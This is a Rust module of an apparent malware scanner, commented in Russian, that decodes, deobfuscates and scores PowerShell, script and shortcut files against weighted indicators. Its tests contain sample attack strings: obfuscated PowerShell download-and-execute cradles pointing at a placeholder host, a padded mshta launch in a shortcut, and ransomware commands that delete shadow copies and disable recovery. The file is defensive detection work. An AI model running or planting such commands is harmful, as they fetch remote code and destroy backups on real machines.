//! Эвристики скриптов: PowerShell, JScript, VBScript, cmd.
//!
//! Признаки и их сочетания — данные в `rules/default.toml` (`[scripts]`).
//! Перед проверкой текст декодируется (UTF-16 с BOM и без, UTF-8) и
//! нормализуется, чтобы простое экранирование и склейка строк не прятали
//! `DownloadString` и `Invoke-Expression`. Идея таблицы весов с
//! сочетаниями — из wenle-edr (MIT), реализация своя; у wenle-edr
//! `.ps1` в UTF-16 проходил мимо эвристик, здесь он декодируется.

use crate::scan::RuleMatch;
use smoky_core::rules::ScriptRules;
use std::borrow::Cow;
use std::cell::LazyCell;
use std::collections::BTreeSet;

/// Сколько байтов скрипта или XML проверять. Больше бывает только у
/// редких собранных в один файл программ на JavaScript.
pub const MAX_TEXT: usize = 16 * 1024 * 1024;

/// Начало и конец слишком длинных данных: код прячут и за мегабайтами
/// комментариев. `true` — середина не попала. Куски чётной длины, чтобы
/// не сбить UTF-16.
pub fn clip(data: &[u8]) -> (Cow<'_, [u8]>, bool) {
    if data.len() <= MAX_TEXT {
        return (Cow::Borrowed(data), false);
    }
    let half = MAX_TEXT / 2;
    let tail = (data.len() - half) & !1;
    (
        Cow::Owned([&data[..half], b"\n\0", &data[tail..]].concat()),
        true,
    )
}

/// Это скрипт по расширению имени.
pub fn is_script(name: &str, rules: &ScriptRules) -> bool {
    name.rsplit_once('.')
        .is_some_and(|(_, ext)| rules.extensions.iter().any(|e| e.eq_ignore_ascii_case(ext)))
}

/// Байты → текст: BOM UTF-16 LE/BE и UTF-8; без BOM — UTF-16 LE, если в
/// начале каждый второй байт нулевой (так сохраняет PowerShell 5).
/// Длинные данные — не целиком, см. [`clip`].
pub fn decode(data: &[u8]) -> String {
    let data = &*clip(data).0;
    let utf16 = |bytes: &[u8], le: bool| {
        let units: Vec<u16> = bytes
            .as_chunks::<2>()
            .0
            .iter()
            .map(|&c| {
                if le {
                    u16::from_le_bytes(c)
                } else {
                    u16::from_be_bytes(c)
                }
            })
            .collect();
        String::from_utf16_lossy(&units)
    };
    if let Some(rest) = data.strip_prefix(&[0xff, 0xfe]) {
        return utf16(rest, true);
    }
    if let Some(rest) = data.strip_prefix(&[0xfe, 0xff]) {
        return utf16(rest, false);
    }
    if let Some(rest) = data.strip_prefix(&[0xef, 0xbb, 0xbf]) {
        return String::from_utf8_lossy(rest).into_owned();
    }
    let head = &data[..data.len().min(512)];
    let odd_zeros = head.iter().skip(1).step_by(2).filter(|&&b| b == 0).count();
    if head.len() >= 8 && odd_zeros * 10 >= head.len() / 2 * 9 {
        return utf16(data, true);
    }
    String::from_utf8_lossy(data).into_owned()
}

/// Нормализовать: нижний регистр, без `` ` `` и `^`, строки `'a'+'b'`,
/// `"a"+"b"`, `"a" & "b"` склеены.
pub fn normalize(text: &str) -> String {
    let lower: String = text
        .chars()
        .filter(|&c| c != '`' && c != '^')
        .flat_map(char::to_lowercase)
        .collect();
    let b = lower.as_bytes();
    let mut out = String::with_capacity(lower.len());
    let mut i = 0;
    while i < b.len() {
        let c = b[i];
        if c == b'\'' || c == b'"' {
            // Закрывающая кавычка, пробелы, + или &, пробелы, та же кавычка
            let mut j = i + 1;
            while j < b.len() && b[j] == b' ' {
                j += 1;
            }
            if j < b.len() && (b[j] == b'+' || b[j] == b'&') {
                let mut k = j + 1;
                while k < b.len() && b[k] == b' ' {
                    k += 1;
                }
                if k < b.len() && b[k] == c {
                    i = k + 1;
                    continue;
                }
            }
        }
        // Байты UTF-8 копируем как есть: границы символов не рвём, потому
        // что пропускаем только ASCII
        let start = i;
        i += 1;
        while i < b.len() && (b[i] & 0xc0) == 0x80 {
            i += 1;
        }
        out.push_str(&lower[start..i]);
    }
    out
}

/// Текст только из ASCII: признаки ищут латиницу, а на остальных буквах
/// границы слов (`\b`) в regex в десятки раз медленнее. Буква остаётся
/// частью слова, пробел — пробелом.
fn latin(text: &str) -> String {
    text.chars()
        .map(|c| match c {
            c if c.is_ascii() => c,
            c if c.is_alphanumeric() => '_',
            c if c.is_whitespace() => ' ',
            _ => '\u{1}',
        })
        .collect()
}

/// Признаки и сочетания, найденные в скрипте: (id, причина, MITRE, оценка).
pub fn indicators(data: &[u8], rules: &ScriptRules) -> Vec<(String, String, String, u32)> {
    text_indicators(&decode(data), rules, None)
}

/// Что в тексте выполняется само (для сочетаний `from_auto_run`).
pub type AutoRun<'a> = &'a dyn Fn(&str) -> String;

fn text_indicators(
    source: &str,
    rules: &ScriptRules,
    auto_run: Option<AutoRun<'_>>,
) -> Vec<(String, String, String, u32)> {
    let text = latin(&normalize(source));
    let mut found: Vec<(String, String, String, u32)> = rules
        .indicators
        .iter()
        .filter(|i| i.pattern.is_match(&text))
        .map(|i| (i.id.clone(), i.reason.clone(), i.mitre.clone(), i.score))
        .collect();
    let ids: BTreeSet<String> = found.iter().map(|f| f.0.clone()).collect();
    // Разбор на процедуры нужен редко: только если сочетание вообще есть
    let auto_ids: LazyCell<Option<BTreeSet<&str>>, _> = LazyCell::new(|| {
        let text = latin(&normalize(&auto_run?(source)));
        Some(
            rules
                .indicators
                .iter()
                .filter(|i| ids.contains(&i.id) && i.pattern.is_match(&text))
                .map(|i| i.id.as_str())
                .collect(),
        )
    });
    for c in &rules.combos {
        let fires = |has: &dyn Fn(&str) -> bool| {
            c.all.iter().all(|id| has(id)) && (c.any.is_empty() || c.any.iter().any(|id| has(id)))
        };
        if fires(&|id| ids.contains(id))
            && (!c.from_auto_run
                || auto_ids
                    .as_ref()
                    .is_none_or(|auto| fires(&|id| auto.contains(id))))
        {
            found.push((c.id.clone(), c.reason.clone(), c.mitre.clone(), c.score));
        }
    }
    found
}

/// Сильнейший признак плюс половина остальных, не выше потолка.
pub fn score(found: &[(String, String, String, u32)], rules: &ScriptRules) -> u32 {
    let mut s: Vec<u32> = found.iter().map(|f| f.3).collect();
    s.sort_unstable_by(|a, b| b.cmp(a));
    let total = match s.split_first() {
        Some((top, rest)) => top + rest.iter().sum::<u32>() / 2,
        None => 0,
    };
    total.min(rules.max_score)
}

/// Совпадение для отчёта, если признаки набрали порог.
pub fn heuristic_match(data: &[u8], rules: &ScriptRules, location: &str) -> Option<RuleMatch> {
    text_match(
        &decode(data),
        rules,
        "SMOKY_Script_Heuristics",
        location,
        None,
    )
}

/// То же для готового текста: скрипт, макрос, содержимое документа.
pub fn text_match(
    text: &str,
    rules: &ScriptRules,
    rule: &str,
    location: &str,
    auto_run: Option<AutoRun<'_>>,
) -> Option<RuleMatch> {
    let found = text_indicators(text, rules, auto_run);
    let score = score(&found, rules);
    if found.is_empty() || score < rules.report_score {
        return None;
    }
    let mitre: BTreeSet<&str> = found.iter().map(|f| f.2.as_str()).collect();
    Some(RuleMatch {
        rule: rule.into(),
        namespace: "smoky-heuristics".into(),
        description: found
            .iter()
            .map(|f| f.1.as_str())
            .collect::<Vec<_>>()
            .join("; "),
        author: "smoky".into(),
        score: i64::from(score),
        reference: format!(
            "MITRE ATT&CK {}",
            mitre.into_iter().collect::<Vec<_>>().join(", ")
        ),
        location: location.to_string(),
    })
}

/// Программы, которые выполняют переданную им команду или скрипт.
const INTERPRETERS: &[&str] = &[
    "powershell.exe",
    "pwsh.exe",
    "cmd.exe",
    "mshta.exe",
    "wscript.exe",
    "cscript.exe",
    "rundll32.exe",
    "regsvr32.exe",
    "msiexec.exe",
    "conhost.exe",
    "forfiles.exe",
    "certutil.exe",
    "bitsadmin.exe",
];

/// Ярлык (`.lnk`): признаки скриптов в команде, которую он выполнит, плюс
/// признаки самого ярлыка — запуск интерпретатора и аргументы, сдвинутые
/// пробелами за край поля «Объект» в свойствах. Так рассылают ярлыки в
/// архивах вместо документов.
pub fn shortcut_match(data: &[u8], rules: &ScriptRules, location: &str) -> Option<RuleMatch> {
    let link = smoky_core::lnk::parse(data)?;
    let base = link
        .target
        .rsplit(['\\', '/'])
        .next()
        .unwrap_or_default()
        .to_ascii_lowercase();
    let interpreter = INTERPRETERS.contains(&base.as_str()) && !link.arguments.trim().is_empty();
    let text = format!("{} {}", link.command_line(), link.relative_path);
    let mut found = indicators(text.as_bytes(), rules);
    if found.is_empty() && !interpreter {
        return None;
    }
    if interpreter {
        found.push((
            "lnk_interpreter".into(),
            "Shortcut launches a command interpreter with arguments".into(),
            "T1204.002".into(),
            25,
        ));
        if link.hidden_window() {
            found.push((
                "lnk_hidden".into(),
                "Interpreter window is minimized and not activated".into(),
                "T1564.003".into(),
                20,
            ));
        }
    }
    let padded = link
        .arguments
        .as_bytes()
        .windows(128)
        .any(|w| w.iter().all(|b| b.is_ascii_whitespace()));
    if padded {
        found.push((
            "lnk_padding".into(),
            "Arguments are padded with whitespace to hide the command".into(),
            "T1036".into(),
            30,
        ));
    }
    let score = score(&found, rules);
    if score < rules.report_score {
        return None;
    }
    let mitre: BTreeSet<&str> = found.iter().map(|f| f.2.as_str()).collect();
    Some(RuleMatch {
        rule: "SMOKY_Shortcut_Heuristics".into(),
        namespace: "smoky-heuristics".into(),
        description: format!(
            "{}. Runs: {}",
            found
                .iter()
                .map(|f| f.1.as_str())
                .collect::<Vec<_>>()
                .join("; "),
            smoky_core::redact::command_line(&text.chars().take(512).collect::<String>())
        ),
        author: "smoky".into(),
        score: i64::from(score),
        reference: format!(
            "MITRE ATT&CK {}",
            mitre.into_iter().collect::<Vec<_>>().join(", ")
        ),
        location: location.to_string(),
    })
}

#[cfg(test)]
mod tests {
    use super::*;

    fn rules() -> ScriptRules {
        smoky_core::Rules::builtin().scripts
    }

    fn ids(src: &[u8]) -> Vec<String> {
        indicators(src, &rules()).into_iter().map(|f| f.0).collect()
    }

    #[test]
    fn decodes_utf16_and_normalizes() {
        let s = "IEX (New-Object Net.WebClient).DownloadString('http://x.test/a')";
        let mut le: Vec<u8> = s.encode_utf16().flat_map(|u| u.to_le_bytes()).collect();
        assert_eq!(decode(&le), s, "UTF-16 LE without BOM");
        le.splice(0..0, [0xff, 0xfe]);
        assert_eq!(decode(&le), s);
        let be: Vec<u8> = [0xfe, 0xff]
            .into_iter()
            .chain(s.encode_utf16().flat_map(|u| u.to_be_bytes()))
            .collect();
        assert_eq!(decode(&be), s);
        assert_eq!(
            normalize("I`E`X ('Down'+'loadStr' + 'ing') \"a\" & \"b\" ^p^i^n^g Привет"),
            "iex ('downloadstring') \"ab\" ping привет"
        );
        // Граница слова не сдвигается
        assert_eq!(latin("яiex iex — iex"), "_iex iex \u{1} iex");
    }

    #[test]
    fn code_after_a_long_padding_is_found() {
        let src = "$c = New-Object Net.WebClient; iex $c.DownloadString('http://x.test/p.ps1')";
        let pad = "# padding\r\n".repeat(MAX_TEXT / 11 + 100_000);
        let long = format!("{pad}{src}");
        assert!(clip(long.as_bytes()).1);
        assert!(heuristic_match(long.as_bytes(), &rules(), "").is_some());
        assert!(heuristic_match(format!("{src}\r\n{pad}").as_bytes(), &rules(), "").is_some());
        // UTF-16: хвост не сбивается на полсимвола
        let wide: Vec<u8> = [0xff, 0xfe]
            .into_iter()
            .chain(long.encode_utf16().flat_map(u16::to_le_bytes))
            .collect();
        assert!(heuristic_match(&wide, &rules(), "").is_some());
        assert!(!clip(&[b' '; 5 * 1024 * 1024]).1);
    }

    #[test]
    fn cradle_is_reported_but_never_alert() {
        let src =
            b"$c = New-Object Net.WebClient; I`E`X $c.('Down'+'loadString')('http://x.test/p.ps1')";
        let found = ids(src);
        assert!(found.contains(&"download_exec".to_string()), "{found:?}");
        let m = heuristic_match(src, &rules(), "").unwrap();
        assert!(m.score >= 50 && m.score < 80, "{}", m.score);
        assert!(m.reference.contains("T1059.001"));

        assert!(ids(b"var p='...'; eval(atob(p));").contains(&"js_eval_decoded".to_string()));

        let ransom = b"vssadmin.exe Delete Shadows /All /Quiet\r\nbcdedit /set {default} recoveryenabled No\r\nwbadmin delete catalog -quiet";
        let m = heuristic_match(ransom, &rules(), "x.bat").unwrap();
        assert_eq!(m.location, "x.bat");
        assert!(m.score < 80);
    }

    #[test]
    fn ordinary_scripts_stay_quiet() {
        let quiet: [&[u8]; 4] = [
            b"Get-ChildItem C:\\Logs | Where-Object { $_.Length -gt 1MB } | Remove-Item",
            b"@echo off\r\ncd /d %~dp0\r\nstart \"\" app.exe\r\n",
            b"Invoke-WebRequest https://example.test/tool.zip -OutFile tool.zip\r\nExpand-Archive tool.zip\r\nStart-Process .\\tool\\setup.exe",
            b"var sh = new ActiveXObject('WScript.Shell'); sh.Run('notepad.exe', 1);",
        ];
        // Обычный JS: eval, atob и RegExp.exec по отдельности не признаки
        assert!(ids(b"var x = eval(code); var y = atob(s); /a/.exec(t); f.run(a, 0);").is_empty());
        for q in quiet {
            assert!(
                heuristic_match(q, &rules(), "").is_none(),
                "{}",
                String::from_utf8_lossy(q)
            );
        }
    }

    #[test]
    fn script_extensions() {
        assert!(is_script("a.PS1", &rules()));
        assert!(is_script("dir/x.vbs", &rules()));
        assert!(!is_script("x.exe", &rules()));
        assert!(!is_script("ps1", &rules()));
    }

    fn lnk(target: &str, args: &str, show: u32) -> Vec<u8> {
        let utf16 =
            |s: &str| -> Vec<u8> { s.encode_utf16().flat_map(|u| u.to_le_bytes()).collect() };
        let mut d = vec![0u8; 0x4C];
        d[0] = 0x4C;
        d[4..20].copy_from_slice(&[
            0x01, 0x14, 0x02, 0x00, 0x00, 0x00, 0x00, 0x00, 0xC0, 0x00, 0x00, 0x00, 0x00, 0x00,
            0x00, 0x46,
        ]);
        // HasRelativePath | HasArguments | IsUnicode
        d[0x14..0x18].copy_from_slice(&(0x08u32 | 0x20 | 0x80).to_le_bytes());
        d[0x3C..0x40].copy_from_slice(&show.to_le_bytes());
        for s in [target, args] {
            d.extend((s.encode_utf16().count() as u16).to_le_bytes());
            d.extend(utf16(s));
        }
        d.extend(0u32.to_le_bytes());
        d
    }

    #[test]
    fn malicious_shortcuts() {
        let r = rules();
        let m = shortcut_match(
            &lnk(
                r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                "-w hidden -c IEX (New-Object Net.WebClient).DownloadString('http://x.test/a')",
                7,
            ),
            &r,
            "",
        )
        .unwrap();
        assert_eq!(m.rule, "SMOKY_Shortcut_Heuristics");
        assert!(m.score >= 50 && m.score < 80, "{}", m.score);

        let padded = format!("{}/c start mshta http://x.test/a", " ".repeat(200));
        let m = shortcut_match(
            &lnk(r"C:\Windows\System32\cmd.exe", &padded, 7),
            &r,
            "a.zip",
        )
        .unwrap();
        assert!(m.description.contains("padded"));
        assert_eq!(m.location, "a.zip");
    }

    #[test]
    fn ordinary_shortcuts() {
        let r = rules();
        assert!(shortcut_match(
            &lnk(r"C:\Program Files\App\app.exe", "--profile 1", 1),
            &r,
            ""
        )
        .is_none());
        assert!(shortcut_match(&lnk(r"C:\Windows\System32\cmd.exe", "", 1), &r, "").is_none());
        // Интерпретатор с безобидной командой — ниже порога
        assert!(shortcut_match(
            &lnk(r"C:\Windows\System32\cmd.exe", "/k cd C:\\src", 1),
            &r,
            ""
        )
        .is_none());
        assert!(shortcut_match(b"not a shortcut", &r, "").is_none());
    }
}
